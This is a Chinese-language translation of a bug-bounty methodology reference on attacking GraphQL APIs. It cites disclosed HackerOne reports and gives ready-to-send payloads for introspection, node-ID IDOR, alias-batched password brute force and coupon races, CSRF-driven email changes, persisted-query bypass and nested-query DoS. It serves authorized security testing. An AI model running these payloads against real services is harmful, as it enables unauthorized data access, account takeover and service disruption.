> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/disclosed-reports/hunt-graphql.md](../../disclosed-reports/hunt-graphql.md)

# hunt-graphql — 模式库

> `hunt-graphql` 背后的模式与可验证公开示例。操作者级参考，并非完整枚举。引用的示例是广泛讨论的公开案例，任何读者都能搜索并验证；未引用的模式是来自公开赏金披露、GraphQL 框架文档和 PortSwigger Research 的一般操作者知识积累。

GraphQL 端点在 2025 年是高回报攻击面，因为 schema 很宽（一个端点暴露整个数据模型），认证层往往*位于解析器侧而非传输侧*（因此单个配置错误的解析器会泄露跨租户数据），并且请求形状（`{"query": "..."}`）能绕过大多数基于参数名的 WAF 规则。下面的模式按*攻击通道*组织——内省/schema 发现、授权（通过节点 ID 的 IDOR 和字段级访问）、拒绝服务、通过别名和批处理放大速率限制与竞态，以及通过持久化查询进行的操作混淆——因为 GraphQL 特有的收益来自"解析器检查 A，但操作者通过 B 到达它"。

## 引用的公开示例

### PortSwigger Research — Daniel Thatcher，GraphQL 攻击方法论

- **来源：** PortSwigger Research，Daniel Thatcher 等人关于 GraphQL 安全的作品集。发布于 portswigger.net/research；团队还维护 Web Security Academy GraphQL 实验环境，将这些技术编成教材。
- **模式形态：** Thatcher 记录的 GraphQL 挖掘方法论：发现端点，尝试内省，当内省被禁用时回退到字段建议模糊测试，使用别名批处理放大受速率限制的操作，并探测查询与变更之间的操作混淆，以利用只对错误操作类型运行的授权检查。
- **关键技巧：** 字段建议模糊测试——当内省返回 null/错误时，发送故意拼错字段名的查询，并解析服务器的 "Did you mean...?" 错误响应。服务器在*拒绝*枚举 schema 的同时无意中泄露有效字段名。工具：`clairvoyance` 针对词表自动化此过程。
- **重要性：** 大多数生产 GraphQL 端点在生产构建中禁用内省。停在"内省已禁用，继续下一个"的操作者会错过一切；携带字段建议 + clairvoyance 工作流的操作者仍能找到 schema，并继续处理能带来收益的解析器授权漏洞。

### GitHub Security — GraphQL 深度与节点 ID 设计（面向开发者）

- **来源：** GitHub Security Lab 和工程博客文章，记录 GitHub 如何构造 GraphQL 节点 ID（`base64("TypeName:database_id")`）以及如何施加查询深度限制以防御递归查询 DoS。可按主题搜索 GitHub 博客。
- **模式形态：** 从文档完善的生产 GraphQL 部署中得到的两条相邻经验。(1) 编码 `TypeName:ID` 的节点 ID 为操作者提供"全局对象句柄"，他们可以操纵它，用属于不同类型对象的 ID 获取某一类型的对象——带类型混淆的 IDOR。(2) 没有复杂度限制的深度限制可通过片段展开放大来绕过——纸面上只有 3 层深的查询可以通过片段解析数千个嵌套对象。
- **关键技巧：** 解码你看到的每个节点 ID（`echo "VXNlcjox" | base64 -d` → `User:1`）。寻找 `User:`、`Repository:`、`Organization:`、`PullRequest:` 前缀。然后尝试用错误类型的 ID 获取——`node(id: "User:other-user-id") { ... on User { email role } }`——并观察解析器在返回字段前是否检查所有权。
- **重要性：** 节点 ID IDOR 是单个赏金最高的 GraphQL 漏洞类别。该模式在每个 Relay 风格 GraphQL API 上重复。

### Apollo Server / Hasura 默认内省披露

- **来源：** Apollo Server、Hasura 以及大多数现成 GraphQL 框架默认*启用*内省，除非为生产构建显式关闭。这记录在各个框架的部署指南中，并在已披露赏金报告中以"生产环境启用内省暴露完整 schema"出现。
- **模式形态：** 单独来看，schema 披露是信息性的。_串联后_，它是将隐藏授权漏洞变成可报告严重问题的前提：内省揭示未文档化的变更（`grantAdminAccess`、`setUserRole`、`bypassPaymentCheck`），操作者发现它没有授权防护，低权限用户触发该变更，权限提升。
- **关键技巧：** 单独的内省会被大多数项目以 N/A 拒绝。始终将内省发现与*后果*配对——从低权限会话可达的未文档化变更——并报告后果。
- **重要性：** 不要把报告浪费在裸内省上。内省是侦察；漏洞是它暴露出的变更。

### 持久化查询绕过 — `extensions.persistedQuery` 操作注入

- **来源：** Apollo Server 关于自动持久化查询（APQ）的文档以及针对错误配置的相应安全公告。该类在 Apollo 文档和针对启用 APQ 部署的已披露报告中都有记录。
- **模式形态：** 当 GraphQL 服务器启用 APQ 时，客户端发送 `{"extensions":{"persistedQuery":{"version":1,"sha256Hash":"<hash>"}}}`，服务器将哈希解析为服务器存储的查询字符串。错误配置包括：(a) 当哈希未知时，服务器回退到运行*临时* `query` 字段（"PersistedQueryNotFound" 回退），从而挫败整个允许列表；(b) 服务器接受假值哈希并无比较地处理临时查询；(c) 哈希在客户端计算，服务器信任 (hash, query) 对而不验证哈希是否匹配查询内容。
- **关键技巧：** 当生产端点声称"仅持久化查询"（拒绝临时查询）时，通过在同一请求中发送假哈希和恶意临时查询来测试 APQ 回退。如果服务器运行临时查询并返回其结果，允许列表只是做样子。
- **重要性：** 未测试回退就放弃"仅持久化查询"端点的操作者，会错过一个高影响错误配置，它实际上使整个防御失效。

---

### 字段/查询级授权缺口 → 跨租户 / 私有数据披露

- **来源：** 一个 GraphQL 查询披露了敏感的私有项目数据（$25,000，<https://hackerone.com/reports/1618347>）；查询暴露了其他客户的电子邮件和机密数据（<https://hackerone.com/reports/807448>；<https://hackerone.com/reports/489146>）。
- **模式形态：** GraphQL 字段/类型在查询根处获得授权，但未按字段或按对象授权，因此调用者选择不应看到的字段（email、私有元数据、跨租户对象）。GraphQL 的灵活选择使缺失的字段级检查易于触达。
- **关键技巧：** 内省 schema，然后从无关上下文中请求共享类型（`User`、`Program`、`Account`）上的敏感字段。探测每个字段，不仅 UI 选择的内容——泄露通常是 UI 从不渲染的字段。
- **重要性：** 大规模直接信息泄露；占主导地位的 GraphQL 赏金类别。

### GraphQL 操作参数上的 IDOR

- **来源：** 通过发票 ID 对 `BillingDocumentDownload` / `BillDetails` 操作的 IDOR（<https://hackerone.com/reports/2207248>，$5,000）。
- **模式形态：** GraphQL 查询/变更接受对象 ID（发票、文档、节点）并返回/作用于它，而未限定到查看者——与 REST 相同的 IDOR，但通过类型化操作可达，且常因 REST 端点*已被修复*而被遗漏。
- **关键技巧：** 枚举接受 ID 参数的操作；跨租户交换 ID。始终测试 Relay 的 `node(id:)`/`nodes()` 后门。与 `hunt-idor` 配对。
- **重要性：** GraphQL 重新打开团队以为已在 REST 层关闭的 IDOR。

### 变更别名 / 批处理 → DoS 与速率限制绕过

- **来源：** 账户恢复流程中通过变更别名的 DoS（<https://hackerone.com/reports/3287208>，$12,500）。
- **模式形态：** GraphQL 允许一个请求包含同一变更/字段的许多别名副本。没有按操作的成本限制时，这会放大工作（DoS）或绕过按请求的速率限制（例如在一个 HTTP 请求中暴力尝试 OTP/恢复 N 次）。
- **关键技巧：** 发送包含敏感变更的 100 个别名副本的单个查询（`a: mutation, b: mutation, ...`）。如果全部执行，则没有查询成本/别名限制——报告为 DoS 和/或速率限制绕过。
- **重要性：** GraphQL 特有的放大，REST 没有对应物；为 `hunt-brute-force` 提供输入。

### GraphQL 参数 → 下游注入（search/sort → 引擎）

- **来源：** 传递给下游 Elasticsearch 集群的 `sort_query` 字符串参数启用了 Painless 脚本执行（<https://hackerone.com/reports/3694007>，$7,000）。
- **模式形态：** GraphQL 字符串参数（sort、filter、search DSL）未经清理流入下游引擎——Elasticsearch Painless、SQL 构建器、模板——把查询字段变成注入/RCE 汇聚点。
- **关键技巧：** 追踪每个自由字符串 GraphQL 参数到其后端。对于 search/sort 参数，测试引擎特定的注入（Painless `{{...}}`、ES 查询 DSL、SQL）。在汇聚点处与 `hunt-rce`/`hunt-sqli` 重叠。
- **重要性：** 将 GraphQL 从数据层升级到代码执行。

### 更多已披露报告（此类）

更多高信号公开披露，示例化上述模式；在源头阅读以了解完整技术。

- <https://hackerone.com/reports/792927> — $0
- <https://hackerone.com/reports/3000510> — $0
- <https://hackerone.com/reports/1864188> — $3000
- <https://hackerone.com/reports/1122408> — $3370
- <https://hackerone.com/reports/978143> — $2500
- <https://hackerone.com/reports/770209> — $2500
- <https://hackerone.com/reports/2122671> — $0
- <https://hackerone.com/reports/715192> — $2500
- <https://hackerone.com/reports/877642> — $2500
- <https://hackerone.com/reports/981472> — $2000
- <https://hackerone.com/reports/885539> — $0
- <https://hackerone.com/reports/1969141> — $0
- <https://hackerone.com/reports/342978> — $2500
- <https://hackerone.com/reports/343464> — $2500
- <https://hackerone.com/reports/2218334> — $0
- <https://hackerone.com/reports/1711938> — $0
- <https://hackerone.com/reports/871749> — $0
- <https://hackerone.com/reports/707433> — $0
- <https://hackerone.com/reports/435066> — $0
- <https://hackerone.com/reports/898528> — $0

## 模式库

### 端点发现 — 找到 GraphQL

- **怀疑情形：** Burp 被动扫描显示 POST，带有 `application/json` 请求体，形状为 `{"query": "..."}`。JS bundle 引用 Apollo、Relay、`graphql-tag`, `gql\``。Wayback 或 katana 抓取会发现 `/graphql`, `/api/graphql`, `/v1/graphql`, `/query`, `/gql`, `/graph`。
- **测试：** 使用最简单的有效查询对候选路径进行 GET / POST：
  ```
  POST /graphql HTTP/1.1
  Content-Type: application/json

  {"query":"{ __typename }"}
  ```
  预期响应：`{"data":{"__typename":"Query"}}`（或 `QueryRoot`，取决于框架）。
- **验证：** `__typename` 内省字段返回*任何*非空值即确认 GraphQL。某些框架（Hasura）将其命名为 `query_root`。
- **赏金级别依据：** 仅发现——尚无漏洞。用于确定后续测试范围。

### 完整内省查询（启用时）

- **怀疑情形：** `{ __typename }` 成功。
- **测试：** 发送规范内省查询（Apollo 兼容）：
  ```graphql
  {
    __schema {
      types {
        name
        kind
        fields { name type { name kind ofType { name kind } } }
        inputFields { name type { name kind } }
      }
      queryType { name }
      mutationType { name }
      subscriptionType { name }
    }
  }
  ```
- **验证：** 服务器返回填充的 `types` 数组，包含变更/查询字段名。保存到文件；grep 关键词（`admin`、`internal`、`bypass`、`grant`、`setRole`、`delete`、`secret`、`token`、`password`）。
- **赏金级别依据：** 侦察。单独为信息性；仅当与从披露 schema 中浮现的下游漏洞串联时报告。

### 字段建议模糊测试（内省禁用）

- **怀疑情形：** 内省返回 null、错误或"Introspection is disabled"消息。
- **测试：** 发送故意拼错字段名的查询并解析 "Did you mean...?" 错误：
  ```
  {"query":"{ userrr { id } }"}
  ```
  响应：`{"errors":[{"message":"Cannot query field \"userrr\" on type \"Query\". Did you mean \"user\" or \"users\"?"}]}`
- **验证：** 存在 "Did you mean" 响应。工具——`clairvoyance`（`pip install clairvoyance`）针对词表自动化此过程：
  ```bash
  clairvoyance -o schema.json -w wordlist.txt https://target.com/graphql
  ```
- **赏金级别依据：** 侦察。同内省一样，单独为信息性；对下游发现项起承重作用。

### 节点 ID IDOR（Relay 风格全局对象句柄）

- **怀疑情形：** Schema 使用 Relay 的 `Node` 接口及 `node(id: ID!)` 和 base64 编码的 ID。常见于 GitHub、Shopify、Facebook 以及任何基于 Relay 的 API。
- **测试：** 从你自己的会话中捕获合法节点 ID（例如 `VXNlcjoxMjM=` → `User:123`）。解码，换成受害者 ID 或不同类型，重新编码，然后查询：
  ```graphql
  {
    node(id: "VXNlcjoxOTk5") {
      ... on User { id email name role permissions }
    }
  }
  ```
  跨类型——把 `User` ID 当作 `Repository` 来查询：
  ```graphql
  {
    node(id: "VXNlcjoxMjM=") {
      ... on Repository { name owner { login } }
    }
  }
  ```
- **验证：** 响应包含属于请求会话无权访问的其他账户/其他对象类型的数据。
- **赏金级别依据：** 跨租户数据泄露时为 Critical。同租户跨对象数据泄露时为 High。

### 通过别名批处理绕过速率限制

- **怀疑情形：** 端点按 HTTP 请求限速（登录、OTP、兑换码）。限速器统计请求数，而非操作数。
- **测试：** 通过别名将许多操作打包进一个查询：
  ```graphql
  mutation {
    a1: login(username: "victim", password: "0000")
    a2: login(username: "victim", password: "0001")
    a3: login(username: "victim", password: "0002")
    a4: login(username: "victim", password: "0003")
    a5: login(username: "victim", password: "0004")
  }
  ```
  一个 HTTP 请求 = 一次速率限制命中，但尝试五个密码。
- **验证：** 五个解析器全部触发（响应包含五个 `a1`..`a5` 键及登录结果）。速率限制头（若存在）增加 1，而非 5。
- **赏金级别依据：** 链接到暴力破解时为 Critical（例如在一个请求中通过 1000 个别名尝试 6 位 OTP = 一次速率限制命中下 1000 次尝试）。

### 用于竞态条件放大的别名批处理（有限）

- **怀疑情形：** 解析器在变更状态时进行唯一性或配额检查（优惠券兑换、余额扣减、创建账户）。交叉参考 `hunt-race-condition`。
- **测试：** 在一个请求中发送同一变更的许多别名：
  ```graphql
  mutation {
    r1: redeemCoupon(code: "WELCOME10")
    r2: redeemCoupon(code: "WELCOME10")
    r3: redeemCoupon(code: "WELCOME10")
    r4: redeemCoupon(code: "WELCOME10")
    r5: redeemCoupon(code: "WELCOME10")
  }
  ```
- **验证：** 多个别名对唯一性约束成功，而该约束本应在第一个之后拒绝。_来自 Phase 2E 的重要警告：_ 只有服务器在多线程解析器上*并发*处理别名时，别名批处理才会与解析器竞态。大多数参考实现（Apollo、GraphQL-Ruby、Graphene）*顺序*解析别名。要强制并发，应使用通过 Burp Turbo Intruder 单包攻击的多个 TCP 连接进行并行 HTTP，而非仅靠别名批处理。
- **赏金级别依据：** 竞态获胜（双花确认）时为 Critical。

### 通过 Base64 ID 预测的节点 IDOR

- **怀疑情形：** 节点 ID 遵循可预测模式——`base64("User:" + sequential_int)`。解码三个你自己的 ID，编码方案就显现了。
- **测试：** 为相邻整数生成 ID 并逐个查询。或对低 ID 使用 `base64("User:1")`、`base64("User:2")` 等（管理员用户通常位于低整数）。
- **验证：** 顺序枚举产生跨账户数据。
- **赏金级别依据：** 可到达管理员级账户时为 Critical。

### 通过 GET 的 GraphQL（CSRF 候选）

- **怀疑情形：** 服务器除 POST 外还接受 `GET /graphql?query=...`。
- **测试：**
  ```
  GET /graphql?query={user(id:1){email}} HTTP/1.1
  Cookie: session=victim_session
  ```
  通过在 attacker.com 上提供的可浏览器点击链接确认——如果 Cookie 被附带且 GraphQL 查询以受害者会话触发，则 CSRF 可行。
- **验证：** 带附加 `Cookie` 头的跨源请求执行查询。
- **赏金级别依据：** 单独为 Medium（读操作上的 CSRF）。当 GET 也接受变更时为 High（罕见但见过——通常是错误配置）。验证副作用确实发生，而不仅请求返回 200。

### 通过 GET 的变更（服务器接受 GET 请求上的变更）

- **怀疑情形：** 服务器无论 HTTP 方法如何，都相同地处理 `mutation` 主体。
- **测试：**
  ```
  GET /graphql?query=mutation{changeEmail(newEmail:"attacker@evil.com")} HTTP/1.1
  Cookie: session=victim_session
  ```
- **验证：** 电子邮件确实已更改（通过后续 `GET /api/me` 显示新邮件来验证）。没有验证，200 毫无意义。
- **赏金级别依据：** Critical（带副作用的 CSRF 到变更）。

### 持久化查询回退绕过（`extensions.persistedQuery`）

- **怀疑情形：** 生产端点以 "PersistedQueryNotFound" 或类似消息拒绝临时查询。Apollo Automatic Persisted Queries (APQ) 正在生效。
- **测试：**
  ```json
  {
    "extensions": {
      "persistedQuery": {
        "version": 1,
        "sha256Hash": "0000000000000000000000000000000000000000000000000000000000000000"
      }
    },
    "query": "{ user(id: 1) { email role } }"
  }
  ```
  如果服务器返回 `PersistedQueryNotFound`，不做修改地重试同一请求体——某些服务器会回退到执行 `query` 字段。变体：省略 `sha256Hash`，将其设为 null，将整个 `extensions` 设为 null。
- **验证：** 尽管服务器声称执行允许列表，`query` 字段仍执行并返回数据。
- **赏金级别依据：** Critical。使允许列表防御失效。

### 深度攻击 — 递归嵌套 DoS

- **怀疑情形：** Schema 具有相互引用——`User.friends.friends.friends...`、`Post.author.posts.author.posts...`。
- **测试：**
  ```graphql
  {
    user(id: 1) {
      friends {
        friends {
          friends {
            friends {
              friends {
                friends { id name }
              }
            }
          }
        }
      }
    }
  }
  ```
- **验证：** 服务器响应时间指数增长，或服务器在足够深度时返回 500 / 连接重置。针对基线的统计采样（深度 3 处 10 个请求，深度 8 处 10 个请求）。
- **赏金级别依据：** 单独为 Medium（DoS）。当服务器崩溃或负载增加足以影响其他用户时为 High——在攻击期间通过单独端点上的旁路时序确认。

### 别名放大的 DoS

- **怀疑情形：** 单个昂贵解析器（例如 `expensiveReport`）没有按查询的成本限制。
- **测试：** 在一个请求中发送同一昂贵查询的 1000 个别名——每个别名触发一次完整解析器调用。
  ```graphql
  { r1: expensiveReport, r2: expensiveReport, r3: expensiveReport, ... }
  ```
- **验证：** 响应时间随别名数量线性增长；服务器资源利用率飙升。
- **赏金级别依据：** Medium 至 High，取决于影响。

### 批量查询（顶层数组主体）

- **怀疑情形：** Apollo 和某些服务器接受 `[{ "query": "..." }, { "query": "..." }, ...]` 作为顶层数组主体。
- **测试：**
  ```json
  [
    {"query":"{ user(id:1) { email } }"},
    {"query":"{ user(id:2) { email } }"},
    {"query":"{ user(id:3) { email } }"}
  ]
  ```
- **验证：** 服务器返回响应数组，每个批量查询一个。用于在一次速率限制命中下枚举。
- **赏金级别依据：** 链接到本应被限速器阻止的枚举时为 Critical。

### 字段级授权绕过（解析器侧遗漏）

- **怀疑情形：** 类型具有 `secret`、`password_hash`、`token`、`internal_notes`、`admin_metadata` 字段。类型级解析器授权"用户能否读取该对象？"，但未独立授权每个字段。
- **测试：** 查询你确实有权访问的对象，请求通常隐藏的字段：
  ```graphql
  { me { id email passwordHash recoveryCodes apiToken } }
  ```
- **验证：** 尽管 API 文档声称该字段仅管理员可用或为内部字段，响应仍返回敏感字段。
- **赏金级别依据：** 密码哈希或认证令牌泄露时为 Critical。

### 操作类型混淆（查询 vs 变更）

- **怀疑情形：** 服务器严格授权变更，但将 `query` 视为匿名可读。一个带副作用的解析器被注册为查询而非变更。
- **测试：** 寻找任何名称暗示动作（`createUser`、`sendEmail`、`resetPassword`、`transferFunds`）却注册在 `Query` 而非 `Mutation` 下的字段。以查询触发它：
  ```graphql
  { resetPassword(email: "victim@target.com") { success } }
  ```
- **验证：** 尽管认证中间件仅防护变更，副作用仍发生（邮件发送、密码重置、资金转移）。
- **赏金级别依据：** Critical。

---

## 反模式（误报陷阱）

### 内省返回 null 被声称为"内省已启用"

- **表象：** 你发送完整内省查询，响应为 `{"data":{"__schema":null}}`。内省似乎部分禁用。
- **实际情况：** 当内省被策略禁用时，许多服务器对整个 `__schema` 字段返回 `null`，*而非*错误。响应形状"看起来像"内省成功但未返回数据。将 `data` 读作"内省有效"的操作者提交 N/A。
- **如何证伪：** 内省启用会返回填充的 `types` 数组。`null` 数据即*禁用*。转而使用字段建议模糊测试（`{ userrr { id } }`）和 clairvoyance 以其他方式枚举 schema。

### 响应中的 `errors: null` 被声称为"数据成功泄露"

- **表象：** 响应为 `{"data": {"user": {"email": "victim@target.com"}}, "errors": null}`。操作者断定查询成功。
- **实际情况：** 某些 GraphQL 服务器在部分错误时剥离 `data` 字段并返回 `{"data": null, "errors": [...]}`。其他服务器返回带填充 `errors` 的部分数据。`data` 已填充且 `errors: null` 的组合*可能*是服务器返回了不应返回的数据的错误配置——但也可能是操作者本来就有权进行的合法查询。主体差异规则（Body-Diff Rule）：比较你的会话响应与未认证会话响应，以及与等价于受害者会话令牌的请求。如果只有你的已授权会话看到数据，则未发生 IDOR。
- **如何证伪：** 使用*两个*会话——攻击者（你）和受害者（你控制的第二个账户）。如果攻击者会话查询受害者数据并返回它，那就是 IDOR。如果两个会话都返回自己的数据且都未触及对方，则 API 作用域正确。

### 通过 GET 的 GraphQL CSRF 返回 200 但无副作用

- **表象：** 你通过 GET 发送变更，服务器返回 200 及响应体。报告为 CSRF 到变更。
- **实际情况：** 许多服务器乐于在 HTTP 层从 `query=` 参数解析 `mutation`，但在解析器层拒绝它，因为变更被 HTTP 方法限制为 POST。200 是 GraphQL"解析了你的查询并拒绝了操作"的响应，带填充的 `errors`。变更未执行。
- **如何证伪：** 验证*副作用*。如果变更是 `changeEmail`，测试后获取 `/api/me` 并确认邮件已更改。如果变更是 `transferFunds`，检查余额。没有副作用确认的 200 响应不是成功变更。

### 别名批处理"有效"但操作是顺序的

- **表象：** 你在一个请求中发送 `redeemCoupon` 的 100 个别名，全部 100 个返回 `success: true`。报告为竞态条件双花。
- **实际情况：** 大多数 GraphQL 实现在单个请求内顺序解析别名，保持请求打开直到全部 100 个完成。第一个别名的变更提交，第二个别名的变更撞上唯一性约束，失败或成功取决于约束是按事务还是按行强制。如果响应显示 100 次成功，要么没有约束（那么漏洞是"无配额强制"，而非"竞态条件"），要么约束是行级且数据库乐于插入 100 行。
- **如何证伪：** 测试后检查*服务器状态*——用户实际有 100 张优惠券应用到余额吗？如果是，无论"竞态"与否它都是配额漏洞。如果只应用了一张优惠券且 99 个"成功"响应在下游被忽略，则竞态未获胜。要获得真正的 GraphQL 竞态，使用带独立 TCP 连接的并行 HTTP（Burp Turbo Intruder 单包）——参见 `hunt-race-condition`。

### schema 披露被声称为 Critical 而无后果

- **表象：** 生产环境启用内省揭示完整 schema。因"攻击者拥有整个 API 地图"而报告为 Critical。
- **实际情况：** 单独的 schema 披露是信息性的。HackerOne / Bugcrowd 对"启用内省"的研判默认是 Low 或 N/A，除非与下游发现项配对（未文档化变更可达、敏感字段披露等）。
- **如何证伪：** 不要证伪——要*升级*。在报告之前，在 schema 中查询术语（`admin`、`internal`、`bypass`、`secret`、`grant`、`set`、`delete`、`password`、`token`），找到候选字段，并确认它能从你的会话以不应具有的权限访问。内省随后成为通往真正漏洞的链中的侦察步骤。
